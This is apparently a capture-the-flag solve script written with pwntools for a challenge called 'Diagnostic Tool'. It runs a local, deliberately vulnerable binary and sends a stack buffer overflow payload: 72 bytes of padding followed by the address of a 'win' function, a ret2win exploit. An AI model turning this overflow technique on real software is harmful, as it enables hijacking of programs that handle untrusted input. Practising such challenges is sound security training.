#!/usr/bin/env python3
"""
Solve for 'Diagnostic Tool' (static ret2win).

Usage:
  python3 solve.py                      # exploit ../dist/retwin locally
"""
import os
from pwn import ELF, process, p64, context

context.log_level = "error"

ELF_PATH = os.path.abspath("../dist/retwin")
elf = ELF(ELF_PATH)
WIN_ADDR = elf.symbols["win"]

OFFSET = 72  # 64-byte buf (buf sits at rbp-0x40, per objdump) + 8-byte saved rbp

io = process(ELF_PATH)

payload = b"A" * OFFSET + p64(WIN_ADDR)

io.recvuntil(b"code: ")
io.send(payload)

print(io.recvall(timeout=3).decode(errors="replace"))
